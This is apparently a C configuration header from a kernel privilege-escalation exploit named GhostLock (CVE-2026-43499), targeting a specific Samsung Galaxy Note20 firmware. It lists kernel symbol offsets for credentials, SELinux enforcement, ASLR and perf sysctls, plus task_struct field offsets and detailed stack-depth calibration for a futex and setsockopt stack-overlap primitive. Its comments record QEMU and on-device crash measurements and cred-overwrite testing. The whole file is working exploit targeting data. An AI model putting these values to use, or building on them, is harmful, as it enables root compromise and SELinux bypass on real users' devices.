/*
 * target_c1q.h — GhostLock (CVE-2026-43499) 目标配置：Samsung SM-N981U (c1q)
 *
 * 机型: SM-N981U / c1q / SM8250 / N981USQSDHYG5 / 补丁 2025-07
 * 内核: 4.19.113-27095354 / BL 锁定 / SELinux Enforcing / PANIC_ON_OOPS=y
 * 镜像: tmp/root/kernel_extract/vmlinux.elf（aarch64-linux-gnu-nm 逐项取址）
 * 基址: KIMAGE_TEXT_BASE = 0xffffff8008080000（perf + trace_marker 双方法实测 slide=0）
 *
 * 来源纪律：每个值都标了出处。标 [A] = 本机 vmlinux 符号表/反汇编实证；
 *          标 [C] = 本机设备实测；标 [D] = 待标定，**不要直接信**。
 */

/* ---- image offsets (symbol address minus _text) ---- */
#define OFF_INIT_TASK             0x2baf980ULL  /* [A] init_task        = 0xffffff800ac2f980 */
#define OFF_INIT_CRED             0x24650d0ULL  /* [A] init_cred        = 0xffffff800a4e50d0 */
#define OFF_PERF_PARANOID         0x2b9ed8cULL  /* [A] sysctl_perf_event_paranoid = 0xffffff800ac1ed8c */
#define OFF_SELINUX_STATE         0x2465200ULL  /* [A] selinux_enforcing (int, 1=Enforcing) = 0xffffff800a4e5200
                                                 *     注意：本机是**扁平 int**，不是 4.19.157 的 selinux_state 结构
                                                 *     （+0x08 是 selinux_hooks，__lsm_ro_after_init ⇒ 只读，勿写） */
#define OFF_RND_VA_SPACE          0x2b9eea8ULL  /* [A] randomize_va_space = 0xffffff800ac1eea8 */
#define OFF_INIT_STACK            0x2b80000ULL  /* [A] init_thread_union  = 0xffffff800ac00000 (16 KiB stack) */
#define OFF_SCHED_SETSCHED        0x7c8ccULL    /* [A] __arm64_sys_sched_setscheduler = 0xffffff80080fc8cc */
#define OFF_KALLSYMS_LOOKUP_NAME  0x119fe4ULL   /* [A] kallsyms_lookup_name = 0xffffff8008199fe4 */
#define OFF_SCHEDULE              0x18fbcccULL  /* [A] __schedule = 0xffffff800997bccc */

/* ---- struct offsets（本机 task_struct 逐字段反汇编实证）---- */
#define TASK_PRIO        0xac   /* [A] ldr w8,[x19,#172] 于 rt_mutex_adjust_prio_chain */
#define TASK_CRED        0x7f8  /* [A] cred（real_cred 在 0x7f0）；cred->uid @ +4 */
#define TASK_PI_LOCK     0x8c8  /* [A] raw_spinlock_t pi_lock        (add x26,x19,#0x8c8) */
#define TASK_PI_WAITERS  0x8e0  /* [A] rb_root_cached pi_waiters     (ldr x8,[x19,#2272]) */
#define TASK_PI_BLOCKED  0x8f8  /* [A] rt_mutex_waiter *pi_blocked_on (ldr x25,[x19,#2296]) */

/* ---- 栈几何 ----
 * 本机反汇编（逐帧实测）：
 *   __arm64_sys_futex      sub sp,#0x70
 *   do_futex               sub sp,#0x1e0，rt_waiter @ sp+0xc0（0x818f6bc add x0,sp,#0xc0）
 *   __arm64_sys_setsockopt stp [sp,#-80]!  = 0x50
 *   sock_common_setsockopt stp [sp,#-16]!  = 0x10
 *   jopp_springboard_blr_x8 stp/ldp        = 净 0
 *   udp_setsockopt         stp [sp,#-16]!  = 0x10
 *   ip_setsockopt          stp [sp,#-48]!  = 0x30
 *   do_ip_setsockopt       sub sp,#0x190，copy dst = sp+0x20（0x975846c mov w2,#0x108 / add x0,sp,#0x20）
 *
 * ⇒ **相对几何已由标记实验双重确证**（1900/1902）：
 *     STAMP_OFF(0) = STAMP_DEPTH − WAITER_DEPTH = **0x80**
 *   即 264 字节缓冲的 +0x80 正好落在 waiter+0x00。
 *
 * 下面两个绝对 depth 必须用 tools/probe/stackprobe.c 在本机实测后填入：
 *     depth(sp) = 0x4000 − (sp & 0x3fff)
 * 推导关系（本机帧结构）：
 *     WAITER_DEPTH = do_futex.fp_depth + 0x120          （waiter = fp − 0x120）
 *     STAMP_DEPTH  = do_ip_setsockopt.fp_depth + 0x170  （copy dst = fp − 0x170）
 * 待标定时，两值保持差 0x80 才安全。
 */
#define WAITER_DEPTH 0x328   /* [D] 待 perf 标定（暂借 alioth 值，勿直接用于 leak_own_stack） */
#define STAMP_DEPTH  0x3a8   /* 恢复历史值，配合 G12_TASK_FROM_CUR 复现 kp_ashmem2 */
extern int g_stamp_shift;
#define STAMP_OFF(f) (g_soff_base + g_stamp_shift + (f))   /* G12_SOFF / G12_STAMP_SHIFT 可运行时覆盖 */
extern int g_soff_base;

/* ── R3 量测结果（QEMU fidelity 内核，4.19.113，nokaslr）──────────────────
 * 方法：硬件断点 rt_mutex_adjust_prio_chain，读 $x0(task)->pi_blocked_on 与 ->stack
 * 原始输出（round 1099）：
 *   DEPTH64#1 task=0xffff80007ac0cf80 pid=1374 comm=init
 *             pbo=0xffff00000acd3c38 stack=0xffff00000acd0000 depth=0x3c38
 * 结论：QEMU 64 位 guest 的 WAITER_DEPTH = 0x3c38
 *      （与 round 1069 实测的 32 位 compat 深度 0x3c38 相同）
 * ★A533（round 1196）30 个 KP 全量复核：对每个 Oops 现场取 X25（pi_blocked_on），
 *   计算 X25 - (X25 & ~0x3fff)，**30/30 全部等于 0x3ce0**（无一个例外）。
 *   ⇒ 设备 WAITER_DEPTH = 0x3ce0 已从"三次抽样"升级为"全量统计"，
 *     对应 pselect 载体：bits(G12_BUF_OFF) = 0x3cd8，waiter = bits + 0x08 = 栈基 + 0x3ce0。
 *   ⇒ 期间一度改用 0x3c60 是错的（那只是某次 X25 被 +0x60c 的 ldr x25,[x8,#56] 覆盖后的值）。
 *
 * ── A600（round 1241）R3 复测（wdrun.sh + wdepth.py，QEMU fidelity, nokaslr）──
 * 原始输出：
 *   offsets tasks=0x348 stack=0x20 pi_blocked_on=0x6e8
 *   CHAIN task=0xffff80007a95a7c0 stack=0xffff00000bd68000 pbo=0xffff00000bd6bc38 DELTA=0x3c38
 *   CHAIN task=0xffff80007a958000 stack=0xffff00000b330000 pbo=0xffff00000b333c38 DELTA=0x3c38
 *   CHAIN task=0xffff80007b0f6a00 stack=0xffff00000ba50000 pbo=0xffff00000ba53c38 DELTA=0x3c38
 * ⇒ QEMU 侧 WAITER_DEPTH 再次确认为 0x3c38（4 个任务全部一致）。
 * ⇒ 设备侧仍为 0x3ce0（A533 的 30/30 KP 统计）；两者差 0xA8，属"设备用户态/内核栈帧差"，
 *   不要混用：跨环境跑必须显式给 G12_WAITER_OFF。
 * ★A600 另一条更正：QEMU guest 的 init 本来就是 uid=0，
 *   所以历史上 initrd_mid2b 日志里的 "[after write] uid=0 ... we are root"
 *   **不能**作为"cred 写入成功"的证据（前后都是 0）。要验证必须用 gdb 读内存比对。
 * 注意：**设备实测是 0x3ce0**（KP1602/1613/1616 的 x0 三次确认），
 *      说明设备与该 QEMU 构建的帧深不同，设备侧仍需用 0x3ce0。
 */
#ifndef QEMU_WAITER_DEPTH
#define QEMU_WAITER_DEPTH   0x3c38   /* QEMU fidelity guest（量测值） */
#endif
